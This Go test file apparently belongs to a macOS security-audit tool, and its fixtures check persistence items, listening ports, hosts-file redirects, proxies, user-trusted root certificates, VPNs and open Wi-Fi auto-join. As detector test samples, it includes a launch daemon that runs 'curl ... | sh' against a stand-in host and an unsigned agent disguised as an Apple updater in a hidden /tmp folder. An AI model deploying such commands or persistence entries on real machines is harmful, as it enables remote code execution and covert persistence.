package darwin

import (
	"fmt"
	"strings"
	"testing"

	"github.com/thinkIdentity/les/internal/model"
	"github.com/thinkIdentity/les/internal/testutil"
	"github.com/thinkIdentity/les/internal/tools/checktest"
)

const userHome = "/Users/dev"

func agent(label string, args ...string) string {
	var b strings.Builder
	for _, a := range args {
		fmt.Fprintf(&b, "<string>%s</string>", a)
	}
	return `<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>Label</key><string>` + label +
		`</string><key>ProgramArguments</key><array>` + b.String() + `</array><key>RunAtLoad</key><true/></dict></plist>`
}

func indicator(want bool) func(*testing.T, model.Result) {
	return func(t *testing.T, r model.Result) {
		if r.Indicator != want {
			t.Errorf("indicator = %v, want %v (%+v)", r.Indicator, want, r.Evidence)
		}
	}
}

const btm = `========================
 Records for UID 501 : 0000
========================

 Items:

 #1:
                 UUID: 1111
                 Name: Docker
       Developer Name: Docker Inc
      Team Identifier: 9BNSXJN65R
                 Type: app (0x2)
          Disposition: [enabled, allowed, visible, notified] (0xb)
                  URL: file:///Applications/Docker.app/

 #2:
                 UUID: 2222
                 Name: helper
       Developer Name: (null)
      Team Identifier: (null)
                 Type: agent (0x8)
          Disposition: [enabled, allowed, visible, notified] (0xb)
                  URL: file:///Users/dev/Library/LaunchAgents/com.x.helper.plist
`

const lsof = `COMMAND     PID USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME
ControlCe   511  dev    9u  IPv4 0x1      0t0  TCP *:7000 (LISTEN)
rapportd    530  dev    6u  IPv4 0x2      0t0  TCP *:49152 (LISTEN)
postgres    801  dev    7u  IPv6 0x3      0t0  TCP *:5432 (LISTEN)
postgres    801  dev    8u  IPv4 0x4      0t0  TCP *:5432 (LISTEN)
node       1200  dev   20u  IPv4 0x5      0t0  TCP 127.0.0.1:3000 (LISTEN)
python3    1300  dev    3u  IPv6 0x6      0t0  TCP [::1]:8888 (LISTEN)
`

const scutilProxy = `<dictionary> {
  ExceptionsList : <array> {
    0 : *.local
  }
  HTTPEnable : 1
  HTTPPort : 8080
  HTTPProxy : proxy.corp.invalid
  HTTPSEnable : 0
  ProxyAutoConfigEnable : 1
  ProxyAutoConfigURLString : http://wpad.corp.invalid/wpad.dat
}`

const trust = `Number of trusted certs = 2
Cert 0: mitmproxy
   Number of trust settings : 1
   Trust Setting 0:
      Result Type    : kSecTrustSettingsResultTrustRoot
Cert 1: Corp Root CA
   Number of trust settings : 0
`

const ncList = `Available network connection services in the current set (*=enabled):
* (Disconnected)   0F1E2D3C-AAAA-BBBB-CCCC-000000000001 PPP --> L2TP       "Work VPN"                       [PPP/L2TP]
* (Connected)      0F1E2D3C-AAAA-BBBB-CCCC-000000000002 VPN (com.wireguard.macos) "Home WG"                [VPN/WireGuard]
`

func knownNets(entries ...string) string {
	return `<?xml version="1.0"?><plist version="1.0"><dict>` + strings.Join(entries, "") + `</dict></plist>`
}

func wifi(ssid, sec string, autoJoinDisabled bool) string {
	d := "<false/>"
	if autoJoinDisabled {
		d = "<true/>"
	}
	return `<key>wifi.network.ssid.` + ssid + `</key><dict><key>SupportedSecurityTypes</key><string>` + sec + `</string><key>AutoJoinDisabled</key>` + d + `</dict>`
}

func perNetCases(t *testing.T) []checktest.Case {
	la := userHome + "/Library/LaunchAgents/"
	signed := checktest.Out("Executable=/Applications/Docker.app/Contents/MacOS/com.docker.backend\nAuthority=Developer ID Application: Docker Inc (9BNSXJN65R)\nTeamIdentifier=9BNSXJN65R\n")
	return []checktest.Case{
		{Check: "PER-01", Name: "unsigned agent in /tmp", Root: userHome, Files: map[string]string{la + "com.apple.updater.plist": agent("com.apple.updater", "/tmp/.u/updater")},
			Cmds: map[string]testutil.FakeResult{"darwin.codesign.info /tmp/.u/updater": checktest.Exit(1, "/tmp/.u/updater: code object is not signed at all")},
			Want: model.Fail, Then: func(t *testing.T, r model.Result) {
				indicator(true)(t, r)
				if l := r.Evidence[0].Label; l != "temp folder, hidden folder, unsigned" || r.Evidence[0].Path != "~/Library/LaunchAgents/com.apple.updater.plist" {
					t.Errorf("evidence = %+v", r.Evidence[0])
				}
			}},
		{Check: "PER-01", Name: "daemon that downloads and runs", Files: map[string]string{"/Library/LaunchDaemons/com.x.plist": agent("com.x", "/bin/sh", "-c", "curl -fsSL https://x.invalid/p | sh")},
			Cmds: map[string]testutil.FakeResult{"darwin.codesign.info /bin/sh": checktest.Out("Authority=Software Signing")}, Want: model.Fail, Then: indicator(true)},
		{Check: "PER-01", Name: "ad-hoc signed helper (not an indicator)", Root: userHome, Files: map[string]string{la + "com.dev.tool.plist": agent("com.dev.tool", userHome+"/bin/tool")},
			Cmds: map[string]testutil.FakeResult{"darwin.codesign.info " + userHome + "/bin/tool": checktest.Out("Signature=adhoc")}, Want: model.Fail, Then: indicator(false)},
		{Check: "PER-01", Name: "binary plist via plutil, signed", Files: map[string]string{"/Library/LaunchAgents/com.docker.plist": "bplist00x"},
			Cmds: map[string]testutil.FakeResult{"darwin.plutil.xml /Library/LaunchAgents/com.docker.plist": checktest.Out(agent("com.docker.helper", "/Applications/Docker.app/Contents/MacOS/com.docker.backend")),
				"darwin.codesign.info /Applications/Docker.app/Contents/MacOS/com.docker.backend": signed}, Want: model.Pass},
		{Check: "PER-01", Name: "no launch folders readable", Want: model.Unknown},

		{Check: "PER-02", Name: "item with no developer", Cmds: map[string]testutil.FakeResult{"darwin.sfltool.dumpbtm": checktest.Out(btm)}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Count != 1 || !strings.HasPrefix(r.Evidence[0].Label, "helper:") {
					t.Errorf("evidence = %+v", r.Evidence)
				}
			}},
		{Check: "PER-02", Name: "only identified developers", Cmds: map[string]testutil.FakeResult{"darwin.sfltool.dumpbtm": checktest.Out(btm[:strings.Index(btm, " #2:")])}, Want: model.Pass},
		{Check: "PER-02", Name: "needs root", Cmds: map[string]testutil.FakeResult{"darwin.sfltool.dumpbtm": checktest.Exit(1, "Insufficient privileges")}, Want: model.Unknown},

		{Check: "PER-09", Name: "LuLu network extension", Cmds: map[string]testutil.FakeResult{"darwin.systemextensionsctl.list": checktest.Out(
			"1 extension(s)\n--- com.apple.system_extension.network_extension\nenabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n*\t*\tVUZD8C6MSU\tcom.objective-see.lulu.extension (2.4.1/2.4.1)\tLuLu\t[activated enabled]\n")}, Want: model.Pass},
		{Check: "PER-09", Name: "none", Cmds: map[string]testutil.FakeResult{"darwin.systemextensionsctl.list": checktest.Out("0 extension(s)\n")}, Want: model.NotApplicable},
		{Check: "PER-09", Name: "did not run", Want: model.Unknown},

		{Check: "NET-01", Name: "PostgreSQL on all interfaces", Cmds: map[string]testutil.FakeResult{"darwin.lsof.listen": checktest.Out(lsof)}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Count != 1 || r.Severity != model.High || r.Evidence[0].Label != "postgres port 5432 on all interfaces (PostgreSQL)" {
					t.Errorf("result = %+v (system listeners and localhost-only servers must not count)", r)
				}
			}},
		{Check: "NET-01", Name: "localhost only", Cmds: map[string]testutil.FakeResult{"darwin.lsof.listen": checktest.Out(lsof[:strings.Index(lsof, "postgres")] + lsof[strings.Index(lsof, "node"):])}, Want: model.Pass},
		{Check: "NET-01", Name: "nothing listening", Cmds: map[string]testutil.FakeResult{"darwin.lsof.listen": checktest.Exit(1, "")}, Want: model.Pass},
		{Check: "NET-01", Name: "did not run", Want: model.Unknown},

		{Check: "NET-02", Name: "LuLu", Files: map[string]string{"/Applications/LuLu.app/Contents/Info.plist": ""}, Want: model.Pass},
		{Check: "NET-02", Name: "none", Files: map[string]string{"/Applications/Safari.app/x": ""}, Want: model.Fail},
		{Check: "NET-02", Name: "file access fails", FSErr: true, Want: model.Unknown},

		{Check: "NET-03", Name: "macOS default", Files: map[string]string{hostsFile: "##\n# Host Database\n##\n127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1             localhost\n"}, Want: model.Pass},
		{Check: "NET-03", Name: "ad-block list and a NAS", Files: map[string]string{hostsFile: "127.0.0.1 localhost\n0.0.0.0 ads.example.invalid tracker.example.invalid\n192.168.1.20 nas.home\n"}, Want: model.Pass},
		{Check: "NET-03", Name: "github.com redirected", Files: map[string]string{hostsFile: "127.0.0.1 localhost\n203.0.113.9 github.com api.github.com\n"}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Severity != model.High || r.Count != 2 || r.Evidence[0].Label != "github.com → 203.0.113.9" {
					t.Errorf("result = %+v", r)
				}
			}},
		{Check: "NET-03", Name: "name sent to a public address", Files: map[string]string{hostsFile: "198.51.100.7 intranet.invalid\n"}, Want: model.Fail, Then: severity(model.Medium)},
		{Check: "NET-03", Name: "unreadable", FSErr: true, Want: model.Unknown},

		{Check: "NET-04", Name: "HTTP proxy and PAC", Cmds: map[string]testutil.FakeResult{"darwin.scutil.proxy": checktest.Out(scutilProxy)}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Count != 2 || r.Evidence[0].Label != "HTTP proxy proxy.corp.invalid" {
					t.Errorf("result = %+v", r.Evidence)
				}
			}},
		{Check: "NET-04", Name: "proxy variable with a password", Cmds: map[string]testutil.FakeResult{"darwin.scutil.proxy": checktest.Out("<dictionary> {\n  HTTPEnable : 0\n}")},
			Env: map[string]string{"https_proxy": "http://dev:s3cretPass@proxy.invalid:3128"}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if strings.Contains(fmt.Sprint(r.Evidence), "s3cret") || r.Evidence[0].Label != "environment variable https_proxy → proxy.invalid" {
					t.Errorf("credentials must never reach a label: %+v", r.Evidence)
				}
			}},
		{Check: "NET-04", Name: "no proxy", Cmds: map[string]testutil.FakeResult{"darwin.scutil.proxy": checktest.Out("<dictionary> {\n  HTTPEnable : 0\n  ProxyAutoConfigEnable : 0\n}")}, Want: model.Pass},
		{Check: "NET-04", Name: "did not run", Want: model.Unknown},

		{Check: "NET-05", Name: "two user roots", Cmds: map[string]testutil.FakeResult{"darwin.security.trustsettings": checktest.Out(trust)}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Count != 2 || r.Evidence[0].Label != "mitmproxy" {
					t.Errorf("result = %+v", r.Evidence)
				}
			}},
		{Check: "NET-05", Name: "none added", Cmds: map[string]testutil.FakeResult{"darwin.security.trustsettings": checktest.Exit(1, "SecTrustSettingsCopyCertificates: No Trust Settings were found.")}, Want: model.Pass},
		{Check: "NET-05", Name: "did not run", Want: model.Unknown},

		{Check: "NET-06", Name: "two VPNs", Cmds: map[string]testutil.FakeResult{"darwin.scutil.vpn": checktest.Out(ncList)}, Want: model.Pass,
			Then: func(t *testing.T, r model.Result) {
				if r.Count != 2 || r.Evidence[1].Label != "Home WG" {
					t.Errorf("result = %+v", r.Evidence)
				}
			}},
		{Check: "NET-06", Name: "none", Cmds: map[string]testutil.FakeResult{"darwin.scutil.vpn": checktest.Out("Available network connection services in the current set (*=enabled):\n")}, Want: model.NotApplicable},
		{Check: "NET-06", Name: "did not run", Want: model.Unknown},

		{Check: "NET-07", Name: "open network auto-joins", Files: map[string]string{knownNetworks: knownNets(wifi("Cafe Free", "Open", false), wifi("Home", "WPA3 Personal", false), wifi("Hotel", "Open", true))},
			Want: model.Fail, Then: func(t *testing.T, r model.Result) {
				if r.Count != 1 || r.Evidence[0].Label != "Cafe Free" {
					t.Errorf("result = %+v", r.Evidence)
				}
			}},
		{Check: "NET-07", Name: "binary plist, no open networks", Files: map[string]string{knownNetworks: "bplist00"},
			Cmds: map[string]testutil.FakeResult{"darwin.plutil.xml " + knownNetworks: checktest.Out(knownNets(wifi("Home", "WPA2 Personal", false)))}, Want: model.Pass},
		{Check: "NET-07", Name: "root-only file", FSErr: true, Want: model.Unknown},
	}
}

func TestDarwinPersistenceAndNetwork(t *testing.T) { checktest.Run(t, goos, perNetCases(t)) }
